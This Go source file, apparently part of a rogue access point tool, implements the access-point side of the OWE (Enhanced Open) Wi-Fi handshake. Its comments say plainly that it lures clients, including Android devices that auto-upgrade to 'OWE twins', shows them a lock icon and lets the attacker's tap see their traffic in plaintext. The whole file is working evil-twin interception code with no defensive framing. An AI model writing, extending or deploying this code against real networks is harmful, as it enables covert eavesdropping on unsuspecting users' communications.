package rogue

import (
	"crypto/ecdh"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"math/big"
	"net"

	"golang.org/x/crypto/hkdf"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// OWE (Opportunistic Wireless Encryption, RFC 8110 / 802.11 Enhanced Open):
// an unauthenticated Diffie-Hellman in the association exchange, after which
// the link is regular CCMP. The victim gets a lock icon; we hold the private
// key, so the TAP still sees plaintext. Android 12+ auto-upgrades saved open
// networks to OWE twins; the transition mode (an open BSS pointing at a
// companion OWE BSS) pulls in OWE-profile clients.

const (
	oweGroup     = 19 // NIST P-256, the only group we advertise/accept
	oweExtID     = 32 // OWE DH Parameter element extension id
	oweTransOUI  = 0x1c
	owePubKeyLen = 32 // compact representation: the x-coordinate only
)

var (
	oweP = elliptic.P256().Params().P
	oweB = elliptic.P256().Params().B
)

// oweRSNIE returns the RSN information element of the OWE persona: CCMP with
// the OWE AKM (00-0F-AC:18) and MFPC (bit 7, 0x0080), as OWE clients expect.
func oweRSNIE() []byte {
	return []byte{
		0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 04, 0x01, 0x00,
		0x00, 0x0f, 0xac, 04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x12, 0x80, 0x00,
	}
}

// oweTransitionIE returns the OWE Transition Mode vendor element
// (50:6F:9A:1C) naming the companion BSS for the open one.
func oweTransitionIE(bssid net.HardwareAddr, ssid string) *layers.Dot11InformationElement {
	info := []byte{oweTransOUI}
	info = append(info, bssid...)
	info = append(info, byte(len(ssid)))
	info = append(info, ssid...)
	return &layers.Dot11InformationElement{
		ID:     layers.Dot11InformationElementIDVendor,
		OUI:    []byte{0x50, 0x6f, 0x9a},
		Length: uint8(len(info)),
		Info:   info,
	}
}

// oweDHElement serializes an OWE DH Parameter element (extension id 32) for
// the association response: group || public key x-coordinate.
func oweDHElement(pubX []byte) []byte {
	body := make([]byte, 0, 1+2+len(pubX))
	body = append(body, oweExtID)
	body = binary.LittleEndian.AppendUint16(body, oweGroup)
	body = append(body, pubX...)
	return append([]byte{0xff, byte(len(body))}, body...)
}

// oweParseDH extracts the client's OWE DH public key x-coordinate from an
// association request, tolerating gopacket's element framing (the extension
// id is surfaced in ExtensionID and stripped from Info).
func oweParseDH(pkt gopacket.Packet) (group uint16, pubX []byte, ok bool) {
	for _, layer := range pkt.Layers() {
		ie, isIE := layer.(*layers.Dot11InformationElement)
		if !isIE || ie.ID != 0xff {
			continue
		}
		body := ie.Info
		if ie.ExtensionID == oweExtID {
			// Info starts at the group field
		} else if len(body) > 0 && body[0] == oweExtID {
			body = body[1:]
		} else {
			continue
		}
		if len(body) != 2+owePubKeyLen {
			continue
		}
		group = binary.LittleEndian.Uint16(body[0:2])
		return group, body[2:], true
	}
	return 0, nil, false
}

// owePointFromX reconstructs a P-256 public key from its compact (x-only)
// encoding: either square root works, DH(x, -Y) and DH(x, Y) share the
// x-coordinate, which is all the key derivation reads.
func owePointFromX(xBytes []byte) (*ecdh.PublicKey, error) {
	x := new(big.Int).SetBytes(xBytes)
	if x.Sign() <= 0 || x.Cmp(oweP) >= 0 {
		return nil, errors.New("OWE public key out of range")
	}
	// y² = x³ - 3x + b (mod p)
	y2 := new(big.Int).Mul(x, x)
	y2.Mul(y2, x)
	t := new(big.Int).Sub(oweP, big.NewInt(3))
	t.Mul(t, x)
	y2.Add(y2, t)
	y2.Add(y2, oweB)
	y2.Mod(y2, oweP)
	// p = 3 mod 4, so sqrt is x^((p+1)/4)
	exp := new(big.Int).Add(oweP, big.NewInt(1))
	exp.Rsh(exp, 2)
	y := new(big.Int).Exp(y2, exp, oweP)
	if new(big.Int).Exp(y2, new(big.Int).Rsh(new(big.Int).Sub(oweP, big.NewInt(1)), 1), oweP).Cmp(big.NewInt(1)) != 0 {
		return nil, errors.New("OWE public key is not on the curve")
	}

	// the uncompressed encoding is 0x04 || x || y
	pub := append([]byte{0x04}, x.FillBytes(make([]byte, 32))...)
	pub = append(pub, y.FillBytes(make([]byte, 32))...)
	return ecdh.P256().NewPublicKey(pub)
}

// owePMK completes our half of the OWE exchange: the PMK per RFC 8110 and
// our DH parameter element for the association response.
func owePMK(group uint16, peerX []byte) (pmk []byte, ourElement []byte, err error) {
	if group != oweGroup {
		return nil, nil, errors.New("unsupported OWE group")
	}
	peer, err := owePointFromX(peerX)
	if err != nil {
		return nil, nil, err
	}
	priv, err := ecdh.P256().GenerateKey(rand.Reader)
	if err != nil {
		return nil, nil, err
	}
	z, err := priv.ECDH(peer)
	if err != nil {
		return nil, nil, err
	}
	// our wire public key: the x-coordinate of our point (compact encoding)
	ourX := priv.PublicKey().Bytes()[1 : 1+owePubKeyLen]

	// RFC 8110: prk = HKDF-extract(salt = C || A || group, ikm = z), then
	// PMK = HKDF-expand(prk, "OWE Key Generation", 32). C/A are the compact
	// public key encodings (client first, then ours), group is 2-byte LE.
	salt := append(append([]byte(nil), peerX...), ourX...)
	salt = binary.LittleEndian.AppendUint16(salt, oweGroup)
	hk := hkdf.New(sha256.New, z, salt, []byte("OWE Key Generation"))
	pmk = make([]byte, 32)
	if _, err := hk.Read(pmk); err != nil {
		return nil, nil, err
	}
	return pmk, oweDHElement(ourX), nil
}
